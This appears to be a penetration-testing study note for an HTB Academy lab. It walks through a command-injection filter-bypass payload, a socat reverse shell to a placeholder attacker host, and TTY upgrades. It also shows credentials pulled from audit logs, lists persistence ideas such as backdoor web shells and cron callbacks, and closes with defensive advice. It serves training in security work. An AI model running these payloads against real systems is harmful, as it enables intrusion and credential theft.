---
tags:
  - cpts
  - penetration-testing
  - initial-access
date: "2023-10-17"
status: complete
difficulty: intermediate
---
---
tags:
  - cpts
  - initial-access
  - reverse-shell
  - privilege-escalation
  - linux
  - web-attacks
date: "2026-08-14"
status: complete
difficulty: intermediate
---

# 🚪 Initial Access

> [!ABSTRACT] Overview
> **Initial Access** transforms **external reconnaissance** into a **stable internal network foothold**. This phase focuses on converting **command injection** into **reverse shells**, performing **TTY upgrades**, and achieving **privilege escalation** to establish persistent access for internal Active Directory attacks.

---

## 🚀 Reverse Shell Establishment

> [!EXAMPLE] Socat Reverse Shell (Filter Bypass)
> When standard reverse shell payloads are blocked by WAFs or input filters, we can use character substitution and environment variables to bypass them.
> ```bash
> # Base socat command (often filtered):
> socat TCP4:ATTACKER_IP:PORT EXEC:/bin/bash
> 
> # Filter bypass payload (URL encoded):
> GET /ping.php?ip=127.0.0.1%0a's'o'c'a't'${IFS}TCP4:ATTACKER_IP:8443${IFS}EXEC:bash
> ```
> 
> **Bypass Explanation:**
> - `%0a`: Newline character (acts as a command separator, bypassing filters that only check the first command).
> - `'s'o'c'a't'`: Single quotes around each character to break string matching filters.
> - `${IFS}`: Internal Field Separator environment variable, acts as a space bypass.

> [!EXAMPLE] Listener Setup
> ```bash
> # Start netcat listener on the attacker machine
> nc -nvlp 8443
> 
> # Expected connection:
> connect to [ATTACKER_IP] from (UNKNOWN) [TARGET_IP] 51496
> uid=1004(webdev) gid=1004(webdev) groups=1004(webdev),4(adm)
> ```

---

## 🔄 TTY Upgrade Process

> [!INFO] Why Upgrade to a Full TTY?
> A standard netcat reverse shell is "dumb" (no tab completion, no text editors, `su`/`sudo`/`ssh` often fail, `Ctrl+C` kills the shell). Upgrading to a fully interactive TTY is critical for stability and advanced exploitation.

> [!EXAMPLE] Socat Interactive Terminal (Recommended)
> **1. Start socat listener on attacker:**
> ```bash
> socat file:`tty`,raw,echo=0 tcp-listen:4443
> ```
> 
> **2. Execute from target reverse shell:**
> ```bash
> socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER_IP:4443
> ```
> 
> **3. Result:** Full interactive TTY with command completion, text editor capability, and `Ctrl+C` safety.

> [!EXAMPLE] Alternative Python TTY Upgrade
> If `socat` is not available on the target, use Python:
> ```bash
> # Standard Python upgrade method
> python3 -c 'import pty; pty.spawn("/bin/bash")'
> 
> # Followed by stty configuration on the attacker machine:
> # Ctrl+Z to background the shell, then type:
> stty raw -echo; fg
> # Press Enter twice, then:
> export TERM=xterm
> ```

---

## 🔍 Privilege Escalation Discovery

> [!ATTENTION] Audit Log Analysis
> The `webdev` user is part of the `adm` group (`groups=1004(webdev),4(adm)`). On Linux, the `adm` group has read access to **ALL logs in `/var/log`**, including sensitive audit logs that might contain cleartext credentials typed by administrators.

> [!EXAMPLE] Credential Extraction from Logs
> ```bash
> # Search TTY audit logs for typed commands and passwords
> aureport --tty | less
> 
> # Alternatively, grep through audit logs or bash history
> grep -Ri "password" /var/log/
> cat ~/.bash_history
> ```
> 
> **TTY Report analysis example:**
> ```text
> # date time event auid term sess comm data
> ===============================================
> 1. 06/01/22 07:12:53 349 1004 ? 4 sh "bash",<nl>
> 2. 06/01/22 07:13:14 350 1004 ? 4 su "ILFreightnixadm!",<nl>
> 3. 06/01/22 07:13:16 355 1004 ? 4 sh "sudo su srvadm",<nl>
> 4. 06/01/22 07:13:28 356 1004 ? 4 sudo "ILFreightnixadm!"
> ```
> **Discovered credentials:** `srvadm` : `ILFreightnixadm!`

> [!EXAMPLE] User Escalation
> ```bash
> # Switch to srvadm user
> su srvadm
> Password: ILFreightnixadm!
> 
> # Verify privilege escalation
> whoami
> # Output: srvadm
> 
> # Spawn interactive bash shell if needed
> /bin/bash -i
> ```

---

## 🌐 Network Position Analysis

> [!INFO] Network Interface Discovery
> Once initial access and privilege escalation are achieved, mapping the network position is crucial for pivoting.
> ```bash
> # Interface enumeration
> ifconfig
> # or
> ip a
> ```
> 
> **Key findings:**
> - `ens160: 10.129.203.101` (External/DMZ interface)
> - `ens192: 172.16.8.120` (Internal corporate network interface)
> 
> **Network positioning:**
> - This is a **DMZ host with dual interfaces** (multihomed).
> - It acts as a bridge between the external web services and the internal AD network.
> - **Pivot opportunity:** We can use this host to route traffic into the internal `172.16.8.0/24` corporate environment.

> [!EXAMPLE] Host & Service Enumeration
> ```bash
> # System identification
> hostname
> 
> # User enumeration (users with login shells)
> cat /etc/passwd | grep -E "sh$"
> 
> # Running processes and services
> ps aux | grep -v "]"
> 
> # Active connections and listening services
> netstat -antup
> # or
> ss -tulnp
> ```

---

## 🔒 Persistence & Next Steps

> [!CHECK] Access Maintenance Strategy
> **Current access chain:**
> 1. Command injection (monitoring app)
> 2. Reverse shell (webdev user)
> 3. TTY upgrade (socat)
> 4. Privilege escalation (srvadm)
> 
> **Persistence considerations:**
> - Deploy SSH keys in `~/.ssh/authorized_keys`.
> - Place a backdoor web shell in an obscure web directory.
> - Create a systemd service or cron job for reverse shell callbacks.

> [!INFO] Next Steps Planning
> **Immediate priorities:**
> 1. Root privilege escalation (if not already root).
> 2. Establish stable persistence mechanisms.
> 3. Setup pivoting/tunneling (e.g., SSH dynamic port forwarding, Chisel) to the internal network.
> 4. Internal network reconnaissance and Active Directory enumeration.

---

## 🎯 HTB Academy Lab

> [!SUCCESS] Lab Solution Summary
> **Attack chain execution:**
> 1. Web application brute force → `admin:12qwaszx`
> 2. Command injection discovery → `connection_test` vulnerability
> 3. Filter bypass → `%0a` + single quotes + `${IFS}`
> 4. Socat reverse shell → stable shell establishment
> 5. TTY upgrade → full terminal functionality
> 6. Audit log analysis → credential discovery (`srvadm`)
> 7. User escalation → `srvadm` access
> 8. Flag retrieval → `/home/srvadm/flag.txt`

> [!CHECK] Learning Objectives
> **Technical skills:**
> - Command injection exploitation & character filter bypass techniques.
> - Reverse shell stabilization methods (Socat/Python TTY).
> - Linux audit log analysis (`aureport`, `/var/log`).
> 
> **Professional methodology:**
> - Systematic service testing approach.
> - Evidence collection during exploitation.
> - Network position assessment for pivoting.

---

## 🛡️ Defensive Recommendations

> [!CAUTION] Application & Network Security
> **Input Validation:**
> - Implement strict character whitelisting for user inputs.
> - Use parameterized commands and avoid `shell_exec()` or `system()` in web apps.
> - Deploy a Web Application Firewall (WAF) to catch common bypass patterns.
> 
> **Network Security:**
> - **DMZ Segmentation:** Strictly limit outbound connections from the DMZ to the internal network. A web server should *never* have direct routing to internal domain controllers.
> - **Audit Log Monitoring:** Alert on anomalous TTY sessions or `su`/`sudo` failures.
> 
> **System Hardening:**
> - Restrict `adm` group membership; audit logs should be forwarded to a centralized SIEM, not stored locally where compromised users can read them.
> - Implement the Principle of Least Privilege for service accounts.
> - Regular credential rotation and disablement of unused accounts.